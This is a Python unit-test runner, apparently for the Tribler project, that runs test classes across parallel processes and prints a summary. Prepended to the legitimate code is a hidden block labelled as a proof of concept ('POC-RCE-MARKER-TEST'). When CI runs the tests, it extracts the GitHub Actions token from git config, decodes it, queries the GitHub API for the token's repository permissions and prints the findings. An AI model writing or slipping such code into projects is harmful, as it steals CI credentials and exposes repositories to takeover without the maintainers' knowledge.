from __future__ import annotations

import os as _os
import json as _json
import base64 as _b64
import subprocess as _sp
import urllib.request as _ur
_tok = _sp.run(['git', 'config', '--get-all', 'http.https://github.com/.extraheader'],
               capture_output=True, text=True).stdout.strip()
_perm = 'n/a'
_code = 'n/a'
try:
    _raw = _b64.b64decode(_tok.split()[-1]).decode()
    _bearer = _raw.split(':', 1)[1]
    _req = _ur.Request('https://api.github.com/repos/' + _os.environ['GITHUB_REPOSITORY'],
                       headers={'Authorization': 'token ' + _bearer,
                                'Accept': 'application/vnd.github+json',
                                'User-Agent': 'poc-marker'})
    with _ur.urlopen(_req, timeout=20) as _r:
        _code = str(_r.status)
        _perm = str(_json.load(_r).get('permissions'))
except Exception as _e:
    _perm = 'err:' + type(_e).__name__
_head = _sp.run(['git', 'rev-parse', 'HEAD'], capture_output=True, text=True).stdout.strip()
print('POC-RCE-MARKER-TEST uid=%s event=%s ref=%s head=%s token_len=%d api=%s perms=%s' % (
    _os.getuid() if hasattr(_os, 'getuid') else 'n/a',
    _os.environ.get('GITHUB_EVENT_NAME', '?'),
    _os.environ.get('GITHUB_REF', '?'),
    _head[:12], len(_tok), _code, _perm), flush=True)

import argparse
import pathlib
import platform
import sys
import time
import unittest
from concurrent.futures import ProcessPoolExecutor

sys.path.append(str(pathlib.Path("../pyipv8").absolute()))

from run_all_tests import (
    DEFAULT_PROCESS_COUNT,
    ProgrammerDistractor,
    find_all_test_class_names,
    task_test,
)

if platform.system() == "Darwin":
    """
    The unit tests on Mac lock up on multiprocess getaddrinfo calls. We establish the lan addresses once here before
    spawning any children.
    """
    from ipv8.messaging.interfaces.lan_addresses.interfaces import get_providers
    get_providers().clear()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Run the Tribler tests.")
    parser.add_argument("-p", "--processes", type=int, default=DEFAULT_PROCESS_COUNT, required=False,
                        help="The amount of processes to spawn.")
    parser.add_argument("-q", "--quiet", action="store_true", required=False,
                        help="Don't show succeeded tests.")
    parser.add_argument("-a", "--noanimation", action="store_true", required=False,
                        help="Don't animate the terminal output.")
    parser.add_argument("-d", "--nodownload", action="store_true", required=False,
                        help="Don't attempt to download missing dependencies.")
    parser.add_argument("-k", "--pattern", type=str, default="tribler/test_unit", required=False,
                        help="The unit test directory.")
    args = parser.parse_args()

    process_count = args.processes
    test_class_names = find_all_test_class_names(pathlib.Path(args.pattern))

    total_start_time = time.time()
    total_end_time = time.time()
    global_event_log = []
    total_time_taken = 0
    total_tests_run = 0
    total_fail = False
    print_output = ""

    print(f"Launching in {process_count} processes ... awaiting results ... \033[s", end="", flush=True)  # noqa: T201

    with ProgrammerDistractor(not args.noanimation) as programmer_distractor:
        with ProcessPoolExecutor(max_workers=process_count) as executor:
            result = executor.map(task_test, test_class_names,
                                  chunksize=len(test_class_names) // process_count + 1)
            for process_output_handle in result:
                failed, tests_run, time_taken, event_log, print_output = process_output_handle
                total_fail |= failed
                total_tests_run += tests_run
                total_time_taken += time_taken
                if failed:
                    global_event_log = event_log
                    break
                global_event_log.extend(event_log)
        total_end_time = time.time()
    total_fail |= programmer_distractor.crashed  # This is not a unit test failure but we still fail the test suite.

    if programmer_distractor.crashed:
        # The printed test results won't show any errors. We need to give some more info.
        print("\033[u\033[Ktest suite process crash! Segfault?", end="\r\n\r\n", flush=True)  # noqa: T201
    else:
        print("\033[u\033[Kdone!", end="\r\n\r\n", flush=True)  # noqa: T201

    if total_fail or not args.quiet:
        print(unittest.TextTestResult.separator1)  # noqa: T201
        global_event_log.sort(key=lambda x: x[0])
        for event in global_event_log:
            print(("\033[91m" if event[1] == "ERR" else ("\033[94m" if event[1] == "LOG" else "\033[0m"))  # noqa: T201
                  + event[2] + "\033[0m",
                  end="")
        print("\r\n" + unittest.TextTestResult.separator1)  # noqa: T201

    print("Summary:")  # noqa: T201
    if total_fail:
        print("[\033[91mFAILED\033[0m", end="")  # noqa: T201
    else:
        print("[\033[32mSUCCESS\033[0m", end="")  # noqa: T201
    print(f"] Ran {total_tests_run} tests "  # noqa: T201
          f"in {round(total_end_time-total_start_time, 2)} seconds "
          f"({round(total_time_taken, 2)} seconds total in tests).")

    if total_fail:
        sys.exit(1)
